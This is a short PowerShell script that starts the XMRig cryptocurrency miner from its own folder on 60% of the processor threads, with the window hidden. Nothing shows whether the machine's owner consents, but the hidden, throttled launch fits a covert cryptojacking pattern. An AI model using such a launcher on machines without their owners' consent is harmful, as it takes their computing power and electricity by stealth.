$TotalThreads = [Environment]::ProcessorCount
$Percentage = 60
$UseThreads = [Math]::Max(1, [Math]::Floor($TotalThreads * $Percentage / 100))

$XMRig = Join-Path $PSScriptRoot "xmrig.exe"
$Config = Join-Path $PSScriptRoot "config.json"

Start-Process -FilePath $XMRig `
    -ArgumentList "-c `"$Config`" -t $UseThreads" `
    -WorkingDirectory $PSScriptRoot `
    -WindowStyle Hidden
